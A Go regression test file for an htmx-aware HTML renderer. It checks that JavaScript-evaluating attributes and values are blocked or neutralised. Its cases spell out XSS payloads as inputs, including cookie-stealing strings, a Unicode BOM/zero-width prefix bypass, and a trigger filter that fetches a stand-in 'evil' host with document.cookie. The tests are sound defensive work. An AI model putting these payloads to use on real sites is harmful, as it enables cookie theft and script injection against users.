package htmltmpl_test

// renderer_htmx_jssink_3226_3251_3295_test.go — regression guards for the
// htmx JS-eval value-sink hardening in the htmltmpl renderer.
//
// Issues covered:
//
//   - #3226: the htmx JS-attribute blocklist only recognised hx-vals/hx-headers.
//     hx-vars (htmx's deprecated predecessor to hx-vals) evaluates its ENTIRE
//     value as JavaScript with no "js:" gate — an unconditional XSS sink — and
//     hx-request evaluates a "js:"-prefixed value as JavaScript. Both passed
//     through the Attrs escape hatch verbatim. Remediation: hx-vars is
//     name-blocked by safeAttrName; hx-request is value-sanitised.
//
//   - #3251: the typed HTMXBehavior.Vals ("js:"/"javascript:") and .Trigger
//     ("[jsExpr]" filter) fields were emitted RAW by writeHTMXAttrs, bypassing
//     the sanitisers the Attrs-map path applies to the same attributes.
//     Remediation: the typed path routes Vals/Trigger through the same
//     sanitisers.
//
//   - #3295: sanitiseHTMXJSValSinkValue trimmed only ASCII whitespace, so a
//     U+FEFF BOM / U+200B ZWSP-prefixed "js:" payload survived into hx-vals
//     while htmx's own value.trim() strips the BOM and evaluates it as JS.
//     Remediation: the leading-edge trim strips Unicode Cf-category runes via
//     urlsafe.StripSchemeBypassPrefix.
//
// NEGATIVE-CONTROL: the neutralisation tests FAIL on pre-fix code and PASS with
// the fix. Must never be deleted or weakened.

import (
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/view"
)

// =============================================================================
// #3226 — hx-vars name-blocked; hx-request "js:" value-sanitised (Attrs path)
// =============================================================================

// TestHTMLTmplHxVarsDroppedFromAttrs is the NEGATIVE-CONTROL: an hx-vars /
// data-hx-vars key in a Section's Attrs map must be dropped entirely — no
// hx-vars attribute and no JS payload may appear in the output (issue #3226).
func TestHTMLTmplHxVarsDroppedFromAttrs(t *testing.T) {
	cases := []struct {
		name string
		key  string
	}{
		{"hx-vars", "hx-vars"},
		{"HX-VARS uppercase", "HX-VARS"},
		{"data-hx-vars", "data-hx-vars"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.key: "alert(document.cookie)"},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "hx-vars") {
				t.Errorf("hx-vars survived in Attrs output (issue #3226); got: %s", got)
			}
			if strings.Contains(got, "alert(") {
				t.Errorf("hx-vars JS payload survived (issue #3226); got: %s", got)
			}
		})
	}
}

// TestHTMLTmplHxRequestJSPrefixNeutralised is the NEGATIVE-CONTROL: an
// hx-request value beginning with "js:" (evaluated as JS by htmx) must be
// neutralised to "{}" (issue #3226).
func TestHTMLTmplHxRequestJSPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name string
		key  string
		val  string
	}{
		{"hx-request js:", "hx-request", "js:{timeout: steal()}"},
		{"hx-request JS: upper", "hx-request", "JS:{timeout: steal()}"},
		{"hx-request javascript:", "hx-request", "javascript:alert(1)"},
		{"data-hx-request js:", "data-hx-request", "js:evil()"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{tc.key: tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:") || strings.Contains(lower, "javascript:") {
				t.Errorf("hx-request js: prefix survived (issue #3226); got: %s", got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("hx-request not neutralised to {} (issue #3226); got: %s", got)
			}
		})
	}
}

// TestHTMLTmplHxRequestPlainJSONPassthrough is the POSITIVE CONTROL: a plain
// JSON hx-request config value passes through unchanged (only "js:" is a sink).
func TestHTMLTmplHxRequestPlainJSONPassthrough(t *testing.T) {
	got := renderFragmentStr(t, view.Section{
		Tag:      view.SectionDiv,
		Attrs:    map[string]string{"hx-request": `{"timeout": 100}`},
		Children: []view.Node{view.Text{Value: "x"}},
	})
	if !strings.Contains(got, `hx-request="`) {
		t.Errorf("plain JSON hx-request was unexpectedly dropped/altered; got: %s", got)
	}
	if !strings.Contains(got, "100") {
		t.Errorf("plain JSON hx-request value not preserved; got: %s", got)
	}
}

// =============================================================================
// #3295 — BOM / zero-width prefix before "js:" neutralised (Cf-category strip)
// =============================================================================

// TestHTMLTmplHxValsBOMPrefixNeutralised is the NEGATIVE-CONTROL for the
// Cf-category bypass: a "js:"/"javascript:" payload hidden behind a U+FEFF BOM
// or U+200B ZWSP must still be neutralised to "{}" (issue #3295).
func TestHTMLTmplHxValsBOMPrefixNeutralised(t *testing.T) {
	const (
		bom  = "\uFEFF" // ZERO WIDTH NO-BREAK SPACE (BOM)
		zwsp = "\u200b" // ZERO WIDTH SPACE
		zwj  = "\u200d" // ZERO WIDTH JOINER
	)
	cases := []struct {
		name string
		val  string
	}{
		{"BOM + js:", bom + "js:alert(1)"},
		{"ZWSP + js:", zwsp + "js:alert(1)"},
		{"ZWJ + js:", zwj + "js:alert(1)"},
		{"BOM + javascript:", bom + "javascript:alert(1)"},
		{"BOM + space + js:", bom + " js:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := renderFragmentStr(t, view.Section{
				Tag:      view.SectionDiv,
				Attrs:    map[string]string{"hx-vals": tc.val},
				Children: []view.Node{view.Text{Value: "x"}},
			})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:alert") || strings.Contains(lower, "javascript:alert") {
				t.Errorf("BOM/ZWSP-prefixed js: survived into hx-vals (issue #3295); got: %q", got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("BOM/ZWSP-prefixed value not neutralised to {} (issue #3295); got: %q", got)
			}
		})
	}
}

// =============================================================================
// #3251 — typed HTMXBehavior.Vals / .Trigger routed through the sanitisers
// =============================================================================

// TestHTMLTmplTypedBehaviorValsNeutralised is the NEGATIVE-CONTROL: a "js:"
// value in the TYPED HTMXBehavior.Vals field must be neutralised to "{}" — the
// typed path must not bypass the sanitiser the Attrs path applies (issue #3251).
func TestHTMLTmplTypedBehaviorValsNeutralised(t *testing.T) {
	got := renderFragmentStr(t, view.Canvas{
		ID:       "c1",
		Behavior: view.HTMXBehavior{Post: "/save", Vals: "js:{token: document.cookie}"},
	})
	lower := strings.ToLower(got)
	if strings.Contains(lower, "js:{") {
		t.Errorf("typed HTMXBehavior.Vals js: prefix survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-vals="{}"`) {
		t.Errorf("typed HTMXBehavior.Vals not neutralised to {} (issue #3251); got: %s", got)
	}
}

// TestHTMLTmplTypedBehaviorTriggerStripped is the NEGATIVE-CONTROL: a bracketed
// JS filter in the TYPED HTMXBehavior.Trigger field must be stripped — the
// typed path must not bypass the Attrs-path sanitiser (issue #3251).
func TestHTMLTmplTypedBehaviorTriggerStripped(t *testing.T) {
	got := renderFragmentStr(t, view.Canvas{
		ID:       "c2",
		Behavior: view.HTMXBehavior{Post: "/save", Trigger: "click[fetch('//evil/'+document.cookie)]"},
	})
	if strings.Contains(got, "[fetch(") {
		t.Errorf("typed HTMXBehavior.Trigger bracket filter survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-trigger="click"`) {
		t.Errorf("typed HTMXBehavior.Trigger event name not preserved (issue #3251); got: %s", got)
	}
}

// TestHTMLTmplTypedBehaviorValsTriggerPassthrough is the POSITIVE CONTROL /
// byte-stability guard: a plain JSON Vals and a plain event Trigger pass
// through the typed path unchanged (so generated codegen output is unaffected).
func TestHTMLTmplTypedBehaviorValsTriggerPassthrough(t *testing.T) {
	got := renderFragmentStr(t, view.Canvas{
		ID:       "c3",
		Behavior: view.HTMXBehavior{Post: "/save", Vals: `{"page": 1}`, Trigger: "keyup changed delay:300ms"},
	})
	if !strings.Contains(got, `hx-vals="{&#34;page&#34;: 1}"`) {
		t.Errorf("plain JSON Vals not preserved verbatim (issue #3251 byte-stability); got: %s", got)
	}
	if !strings.Contains(got, `hx-trigger="keyup changed delay:300ms"`) {
		t.Errorf("plain Trigger not preserved verbatim (issue #3251 byte-stability); got: %s", got)
	}
}
